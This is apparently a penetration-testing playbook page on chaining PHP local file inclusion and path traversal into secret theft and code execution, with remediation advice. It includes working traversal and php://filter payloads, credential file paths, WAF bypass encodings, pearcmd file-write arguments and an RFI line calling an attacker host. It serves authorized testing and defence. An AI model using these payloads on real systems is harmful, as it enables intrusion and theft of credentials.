# Chain 04 — LFI / Path Traversal → Source, Secrets, and RCE

> **Chain class:** File path control → file read/include → secrets/source → code execution · **Typical severity:** Medium (single file read) → Critical (RCE/cloud/infra) · **Related:** [vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md) · [payloads/lfi.md](../payloads/lfi.md) · [vulns/12-deserialization.md](../vulns/12-deserialization.md) · [chains/01-ssrf-to-cloud.md](01-ssrf-to-cloud.md)

---

## TL;DR

Path traversal / local file inclusion (LFI) often looks like a "read `/etc/passwd`" bug, but the real chain usually goes further:

```text
Path control (../, encoded, wrapper)
  ├─ Arbitrary file read
  │    ├─ app source/config/.env → DB/cloud/JWT secrets → ATO/cloud access
  │    ├─ SSH keys/cloud credentials/K8s service account token → infrastructure
  │    └─ logs/session files → credentials/tokens
  ├─ Include sink (PHP include/require, template/render)
  │    ├─ php://filter (source disclosure; filter chains → RCE)
  │    ├─ log poisoning (access log / auth log / app log + include)
  │    ├─ session poisoning (write payload into session value + include session file)
  │    ├─ upload temp file race (include temp file before deletion)
  │    ├─ /proc/self/environ (old CGI env poisoning) or fd paths
  │    ├─ phar:// deserialization → gadget chain → RCE ([12])
  │    ├─ pearcmd.php → write file → include → RCE
  │    └─ data://, php://input, expect:// (config-dependent, rare)
  ├─ RFI (allow_url_include=1, rare) → remote script execution
  └─ wrapper chains (php_filter_chain_generator) → RCE without file write
```

The sink's prefix/suffix (`include("/pages/$page.php")`), PHP version, `allow_url_include`, `open_basedir`, file permissions, and available files (logs, sessions, uploads, pearcmd) determine the path. Minimal proof: read two harmless files or base64-read one source file; RCE only in labs/authorized scope with cleanup.

> **Safety:** Reading configs/secrets/files is sensitive; read only what's needed to prove impact and redact secrets. Do not include/modify other users' sessions, poison shared logs on production without coordination, or leave webshells/backdoors. RCE/webshell techniques here are for authorized labs/engagements with explicit permission and a cleanup plan. This repo avoids raw PHP webshell one-liners (endpoint AV); use benign markers for proof and remove artifacts.

---

## 1. Preconditions and branches

| Branch | Needs | Notes |
|---|---|---|
| Arbitrary file read (traversal) | Input into file read/download function without `realpath` confinement | Easiest impact: source/config/keys. Often no RCE needed |
| LFI (include/require) | User input into `include`/`require`/template loader | PHP classic; other languages may have file `require`/template path bugs |
| PHP wrappers | `allow_url_fopen`/`allow_url_include` for some; `php://filter` works with include even when `allow_url_include=Off` (for local files) | `php://filter/convert.base64-encode/resource=index.php` is workhorse |
| Log poisoning | Include sink + readable log file + request data written to log; `open_basedir`/permissions allow | Apache/Nginx access logs, auth logs, app logs. Permissions vary by distro (`adm` group); test lab |
| Session poisoning | Include sink + session file readable + attacker can store input in session (e.g., profile/lang) | Session path `/var/lib/php/sessions/sess_<id>`, `/tmp/sess_<id>`; session ID from cookie |
| Upload temp race | Include sink + file upload feature + `upload_tmp_dir` predictable (`/tmp/phpXXXXXX`) | Race include before temp file deleted; [vulns/20-race-conditions.md](../vulns/20-race-conditions.md) |
| `php_filter_chain_generator` | Include sink + ability to use `php://filter` chain with `convert.iconv.*` filters (iconv extension) | Generates chain that produces arbitrary content (e.g., PHP code) via `php://temp` resource — RCE without writing files/logs. Requires lab validation on exact PHP/iconv config |
| `pearcmd.php` | `pearcmd.php` exists on disk and include path allows absolute/relative include; `allow_url_include` not needed | Use `config-create` to write file, then include it; common in Docker PHP images with PEAR |
| `phar://` | Include sink + `phar` extension + deserialization gadget chain in app/libraries | On PHP < 8.0, `phar://` stream operations automatically unserialize phar metadata, triggering a POP chain. PHP 8.0+ stops automatic metadata unserialization outside direct `getMetadata()` calls, so it only applies if the app calls `getMetadata()` on the attacker-controlled phar. Lab only |
| `/proc/self/environ` | Include sink + readable `/proc/self/environ` + ability to inject HTTP headers into env (old CGI/FastCGI setups) | Modern PHP-FPM doesn't put headers in environ; fallback to other paths |
| `data://`, `php://input`, `expect://` | `allow_url_include=On` (data/php://input), `expect` extension | Rare in modern PHP; test only in labs |
| RFI | `allow_url_include=On` + include remote URL | Rare today; check historically/custom PHP configs |
| Log/token read → creds | Traversal read of app logs/session/cloud secrets | Chain to ATO/infra without RCE |

---

## 2. Chain map

```text
[1] LFI / traversal / include confirmed
        │
        ├─► [A] Read source/config/secrets
        │      ├─ php://filter base64 source → secrets/endpoints/gadgets
        │      ├─ .env, config.php, keys, /proc/self/environ, K8s token, cloud files
        │      └─ DB/cloud/JWT/session forging → ATO/cloud ([01], [08])
        │
        ├─► [B] Include sink + code execution
        │      ├─ Log poisoning (access/auth/app logs) → include log → marker/RCE
        │      ├─ Session poisoning → include session file
        │      ├─ Upload temp race → include temp file
        │      ├─ php filter chain generator → code execution via wrapper chain
        │      ├─ pearcmd.php config-create → write file → include
        │      ├─ phar:// + POP gadget → RCE ([12])
        │      └─ data:// / php://input / expect:// / RFI (config dependent)
        │
        └─► [C] Traversal in download/archive/import → write (Zip Slip) or read secrets → infra
```

---

## 3. Step-by-step

### 3.1 Confirm path control and classify the sink

- Baseline: normal value (`?page=about` or `?file=report.pdf`).
- Negative control: nonexistent value (`?page=nonexistent-7f3a`).
- Traversal probes: `../../../../etc/passwd`, Windows `..\..\..\windows\win.ini`, encoded variants if blocked.
- If the response shows **file content** directly → arbitrary read; if it shows a page shell/errors mentioning include/require, or `php://filter` base64 output renders instead → include sink.
- Error messages: `include(): Failed opening`, `require_once`, `file_get_contents`, framework template errors reveal prefix/suffix and path handling.

### 3.2 Arbitrary read → secrets

1. Read harmless `/etc/hostname` or app-known static file first; show exact content.
2. Read source/config candidates:
   - PHP: `config.php`, `db.php`, `settings.php`, `wp-config.php`, `.env`, `composer.json`, `.git/config`, `/proc/self/environ`, `/proc/self/cmdline`.
   - Other stacks: `.env`, `application.yml`, `application.properties`, `settings.py`, `config.json`, `web.config`, `appsettings.json`.
   - Keys/tokens: `/home/<user>/.ssh/id_rsa`, `/home/<user>/.aws/credentials`, `/run/secrets/...`, `/var/run/secrets/kubernetes.io/serviceaccount/token`, `/root/.ssh/id_rsa` (usually unreadable).
3. Use source to find chains: DB creds, JWT secret, reset token logic, SSRF/RCE endpoints, feature flags, file paths for log poisoning.
4. Cloud/K8s tokens → read-only identity validation (see [chains/01-ssrf-to-cloud.md](01-ssrf-to-cloud.md) for safety/stop points). SSH keys → only use on in-scope hosts with explicit permission; report exposure if not.

**PHP filter source read:**

```text
?page=php://filter/convert.base64-encode/resource=index.php
?page=php://filter/convert.base64-encode/resource=../config.php
?page=php://filter/read=convert.base64-encode/resource=/var/www/html/config.php
```

Decode base64. If prefix is prepended (`/pages/`), use `../` count or absolute path with wrapper; if suffix `.php` is appended, target files ending in `.php` or use wrappers/path tricks (see [vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md)).

### 3.3 Include sink → RCE options (in increasing intrusiveness)

#### A. Log poisoning (classic, no file write in webroot)

1. Confirm include sink (`?page=...`) and readable log path in the environment (lab first):
   - Debian/Ubuntu Apache: `/var/log/apache2/access.log`; Nginx: `/var/log/nginx/access.log` (or `access_log` path); RHEL: `/var/log/httpd/access_log`; XAMPP: `C:\xampp\apache\logs\access.log`.
   - Auth log: `/var/log/auth.log` (Debian) / `/var/log/secure` (RHEL) via SSH usernames (noisy; avoid production).
   - App logs (Laravel `storage/logs/laravel.log`, debug logs, custom request logs) — often more reliable and readable by web user.
2. Put a **harmless unique marker** in `User-Agent` (or path/query) and make a request so it's logged. Check by including the log file via LFI and searching for the marker. This proves log readability.
3. For code execution proof in a lab/authorized target, put executable content in the header. To avoid endpoint AV/quarantine and quoting issues, a **benign marker script** (echo/print a fixed string or `php_uname()`/`whoami`) is enough proof; remove evidence (rotate logs if authorized) afterward. For blind execution, use a callback payload (`file_get_contents`/curl to `$COLLAB` or DNS) — still keep it benign and clean up logs.
4. Apache logs the request line raw (path and query); `User-Agent` is usually logged raw too, though some configurations/apps URL-encode it. If quotes/characters are encoded in the log, place the payload in a part of the request that is logged unencoded (e.g., the query string in the request line) and test in a lab.
5. Include the log path via the LFI; if the sink appends `.php`, logs do not end in `.php`, so use a wrapper-free sink, pearcmd, filter chains, or another technique.

**Safer alternative (base64 filter on logs):** send base64 text in `User-Agent` that decodes to PHP via `php://filter/convert.base64-decode/resource=/var/log/apache2/access.log`. The `convert.base64-decode` filter skips non-base64 characters from the surrounding log lines, so the encoded payload decodes to executable PHP. This is useful when raw PHP tags/quotes in headers are blocked or mangled.

#### B. Session poisoning (reliable when app stores input in session)

1. Identify a field the app stores in `$_SESSION` (e.g., `lang`, `theme`, `name`, `profile`), and your session cookie (`PHPSESSID`).
2. Set the field to a benign marker and include the session file (`/var/lib/php/sessions/sess_$PHPSESSID`, `/tmp/sess_$PHPSESSID`, or path discovered via `session.save_path` from phpinfo/config/source). If marker appears → readable.
3. Lab/authorized RCE: set field to executable content (with session serialization format in mind, e.g., `lang|s:...:"...";` — the payload in the value is executed when included if it contains PHP tags; surrounding serialization text is output as HTML/text, fine). Include session file → execution.
4. Clean up: clear the session value/session file (destroy session), rotate/delete any written artifacts.

#### C. Upload temp file race

1. File upload creates a temp file (`/tmp/phpXXXXXX` on Linux; `upload_tmp_dir`) before moving/deleting it. The random filename is not normally observable from the upload response, and brute-forcing names mid-race is impractical; `/proc/self/fd` does not help across processes. Treat the upload-temp race as a niche lab technique.
2. In lab/authorized scope, race: upload a file with benign executable marker, concurrently include likely temp paths before deletion/move. Requires timing and `upload_tmp_dir` known or discoverable via `phpinfo`/source/errors; use [vulns/20-race-conditions.md](../vulns/20-race-conditions.md).
3. Clean up uploaded files.

#### D. `php_filter_chain_generator` (no file write required)

The synacktiv tool generates a `php://filter/.../resource=php://temp` chain of `convert.iconv.*` filters that produces arbitrary bytes when included/output. Use for **benign proof** (e.g., produce `<?php echo 7*7; ?>` or a fixed marker) in labs/authorized targets; run `php_filter_chain_generator.py --chain '<code>'` from the official repo and pass the output as the LFI value. Verify PHP version/iconv support; chains can be long (URL/header length limits) and WAFs may block `php://filter`/`convert.iconv`. This is a lab-proven technique; results depend on the exact environment.

#### E. `pearcmd.php`

If `/usr/local/lib/php/pearcmd.php` (or `/usr/share/php/pearcmd.php`) exists and is readable in include path, including it lets you pass query args like `+config-create+/&file=/usr/local/lib/php/pearcmd.php&/marker/7f3a.php` to write a file (e.g., a marker or benign PHP file) and then include that file. Common in official PHP Docker images/CTFs; not guaranteed. Use benign content for proof; delete written file afterward (via same technique if needed).

#### F. `phar://` deserialization

If the app has a **POP chain** (classes with `__destruct`/`__wakeup`/`__toString` gadgets — see [vulns/12-deserialization.md](../vulns/12-deserialization.md)), uploading a PHAR archive triggers automatic metadata deserialization on PHP < 8.0 when a `phar://` stream operation occurs. On PHP 8.0+, metadata is only unserialized if the app calls `getMetadata()` directly. Uploading a PHAR (often disguised as an image) and then triggering `phar://uploads/avatar.jpg` via the LFI achieves RCE only when both the PHP-version condition and a gadget chain hold. Lab only for RCE proof; no persistence.

#### G. `data://`, `php://input`, `expect://`, RFI

- `data://text/plain,<?php ... ?>` or `php://input` with POST body code → works only if `allow_url_include=On`; modern PHP defaults Off.
- `expect://id` → only if expect extension installed (rare).
- RFI: `?page=http://$ATTACKER/x.txt` → if included/executed, RCE; first test with harmless text to confirm callback, then benign executable marker in lab. Modern PHP `allow_url_include=Off` makes RFI uncommon, but legacy/custom configs possible.

### 3.4 Traversal in download/archive contexts

- Download endpoint arbitrary read → secrets directly; no include needed.
- Zip Slip / archive extraction with `../` filenames → arbitrary file write (webroot, cron, config) → RCE chain ([vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md), [vulns/11-file-upload.md](../vulns/11-file-upload.md)).
- Template/theme/language selector traversal → include/execute template files or read secrets; may chain with SSTI ([vulns/10-ssti.md](../vulns/10-ssti.md)).

---

## 4. Concrete proof examples (lab/authorized)

**File read proof (minimal):**

```http
GET /download?file=../../../../etc/hostname HTTP/1.1
Host: $TARGET

HTTP/1.1 200 OK
Content-Disposition: attachment; filename="hostname"
Content-Type: application/octet-stream

ip-10-0-1-23
```

**Source disclosure via filter:**

```text
GET /index.php?page=php://filter/convert.base64-encode/resource=config.php
→ base64 → decode → shows DB_HOST/DB_PASS/[REDACTED] → proves access to source/config
```

**Log poisoning proof (lab, benign marker):**

1. Request with `User-Agent: lfi-marker-7f3a` → include `/var/log/apache2/access.log` → response contains `lfi-marker-7f3a`.
2. In lab only, send User-Agent with benign executable marker (`print("LOG-RCE-7f3a");` in PHP tags; use base64/decode generation if AV issues) → include log → output `LOG-RCE-7f3a`.
3. Cleanup: rotate/truncate log if authorized; remove any written files/sessions.

**Config → ATO proof (own account):** read `.env`/`config.php` → find `SECRET_KEY`/JWT secret/DB creds → validate minimally (forge session for your own test account in lab, or read-only DB/identity check) → report exposure; don't access real user data.

---

## 5. Obstacles and bypasses

| Obstacle | Options (authorized scope only) |
|---|---|
| `../` stripped once | Nested `....//`, encodings `%2e%2e%2f`, double encoding, backslash on Windows |
| Prefix prepended (`/pages/`) | Increase `../` depth; absolute path via wrapper (`php://filter/...resource=/etc/passwd`); `/proc/self/root/...` when `open_basedir` allows `/proc` |
| Suffix appended (`.php`) | Logs and sessions do not end in `.php`, so they are not directly includable. Target existing `.php` files (`php://filter` source disclosure), use `pearcmd`, filter chains that generate code without reading a file, or an LFI sink without a suffix. Path truncation was fixed in PHP 5.3.4 and does not work on modern versions |
| `open_basedir` restricts paths | Allowed dirs (webroot/uploads/tmp); `/proc/self/root` only if `/proc` is within the allowed paths; wrapper chains with `php://temp` (no filesystem access needed); phar in uploads; pearcmd in an allowed path; read source/config within allowed dirs |
| `allow_url_include=Off` | No RFI/data/php://input; use local include techniques: logs/sessions/filters/phar/pearcmd/upload temp |
| WAF blocks `php://filter` / `../` | Encoding, case, double-encoding, wrapper syntax variants (`php://filter/read=...`, `php://filter/convert.base64-encode/...`), parameter pollution, chunked transfer; see [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md), [bypass/01-encoding-and-parsers.md](../bypass/01-encoding-and-parsers.md) |
| Logs unreadable by web user | Check permissions; session files usually readable; app logs may be readable; upload temp race; php filter chain generator; pearcmd; `/proc/self/fd` |
| Session file path unknown | Common paths `/var/lib/php/sessions`, `/tmp`, `session.save_path` from phpinfo/config/source; probe include of guessed path with marker value |
| No PHP (other languages) | Arbitrary read/secrets still likely; Jinja/Twig template path traversal → SSTI/file read ([10](../vulns/10-ssti.md)); Node/Python dynamic require/import rarely direct; logs poisoning depends on interpreter |
| RCE blocked by AppArmor/SELinux/noexec | Fall back to secrets/source read, cloud metadata/tokens, credential reuse; file read can still be critical |

---

## 6. Evidence and cleanup

- **Evidence:** exact LFI/read request + response; source/config snippet redacted; marker proof for log/session readability; RCE proof from benign command/callback; note paths resolved and filters used. Do not include full secrets in report; show key names/prefixes and validation result.
- **Cleanup:** remove any files written (webroot markers, pearcmd config, phar uploads), clear session values, submit log cleanup request/rotate logs if authorized, delete test accounts/tokens, stop callbacks. Note in report what was created and removed.
- **Severity:** arbitrary source/config read with secrets = High/Critical (depends on secrets/scope); RCE = Critical; path traversal limited to non-sensitive files = Medium/Low; log read alone may be Medium unless credentials/tokens exposed.

---

## 7. Remediation

### Primary

1. **Don't accept file paths from users.** Map opaque IDs to server-side files (`?page=about` → allowlist map) or store files in a DB/object store with access control.
2. If paths must be used, **canonicalize** (`realpath`/`os.path.realpath`/`Path.resolve`) and verify the resolved path is within the intended base directory, then validate extension/allowlist. Reject nulls/control chars; use strict filename allowlists; strip path separators where possible.
3. **Disable remote/dangerous wrappers:** set `allow_url_include=Off` and `allow_url_fopen=Off` if not needed; constrain `open_basedir` to the webroot/uploads with minimal allowed dirs; remove the unused `expect` extension. The `phar://` wrapper ships with the bundled phar extension, so block wrapper schemes in path validation and never pass user-controlled paths to include/require. Remove `pearcmd.php` if PEAR is unused, or keep it outside the include path.
4. **Sink-specific:** PHP include never built from request input; template engines map template names to files (no path concatenation); download endpoints serve via controller with auth checks + `X-Content-Type-Options: nosniff`/`Content-Disposition: attachment`.
5. **Logs/sessions:** set the session save path outside web-readable dirs with restricted permissions (e.g., `0700`, owned by the web user, not readable by other tenants); keep logs unreadable by the web user where possible; encode/escape request data written to logs; do not store raw PHP-tag-bearing user input in sessions. Disabling `allow_url_include` does not stop local session/log poisoning when an include sink exists — fix the sink itself.

### Defense in depth

- Least-privilege web user; read-only filesystem/containers where possible; webroot not writable by app (deploy artifacts separately);
- Disable dangerous PHP settings (`expose_php=Off`, `display_errors=Off`, `allow_url_include=Off`, `open_basedir`; `disable_functions` is defense-in-depth only and bypassable), remove unused PEAR, and keep PHP patched;
- Store secrets in secret managers/env not files readable by web user; don't place cloud credentials/SSH keys on web servers; use instance roles/Workload Identity with least privilege;
- WAF rules for traversal/wrappers are speed bumps; monitor for suspicious `php://`, `..`, log/session includes;
- Regular SAST/DAST and source review of include/file functions.

---

## 8. Checklist

- [ ] Confirmed path control and classified sink (read vs include); baseline/negative control recorded
- [ ] Tested traversal/Linux/Windows/encoding bypasses; identified prefix/suffix/filters
- [ ] Read harmless file first, then minimal source/config; redacted secrets; stopped before unnecessary data
- [ ] Checked secrets chain: DB/cloud/JWT/SSH/K8s tokens; validated only read-only/in scope
- [ ] Tested include-sink RCE options in order of intrusiveness: php filter chain / pearcmd / session / logs / upload race / phar / data/input/RFI (lab/authorized only)
- [ ] Used benign marker proofs; no raw webshells left; no persistence/backdoors
- [ ] Cleaned up written files, session values, uploaded phars, test entries; coordinated log cleanup if needed
- [ ] Verified out-of-scope systems not touched (cloud metadata/internal hosts only if in scope)
- [ ] Report includes path/sink details, exact requests, redacted evidence, impact, cleanup, and code/config-level remediation

---

## 9. References

- [vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md), [payloads/lfi.md](../payloads/lfi.md)
- [vulns/12-deserialization.md](../vulns/12-deserialization.md) (PHAR/POP chains), [vulns/20-race-conditions.md](../vulns/20-race-conditions.md) (upload temp race), [vulns/10-ssti.md](../vulns/10-ssti.md) (template path traversal)
- [chains/01-ssrf-to-cloud.md](01-ssrf-to-cloud.md), [chains/05-upload-to-rce.md](05-upload-to-rce.md)
- PortSwigger Web Security Academy file path traversal / LFI labs; PayloadsAllTheThings File Inclusion/Directory Traversal; HackTricks LFI/RCE via PHP filters/sessions/logs; `php_filter_chain_generator` (synacktiv) README; `php_filter_chain_generator`/`pearcmd`/`phpinfo LFI` write-ups for lab reproduction.
- PHP manual: stream wrappers, `php://filter`, `allow_url_include`, `open_basedir`, session config; OWASP File Inclusion/Path Traversal guidance; CWE-22/CWE-98.

**Next chain:** [05 Upload → RCE](05-upload-to-rce.md) · [00 Chain engineering](00-chain-engineering.md) · [Checklist: web app](../checklists/web-app.md)
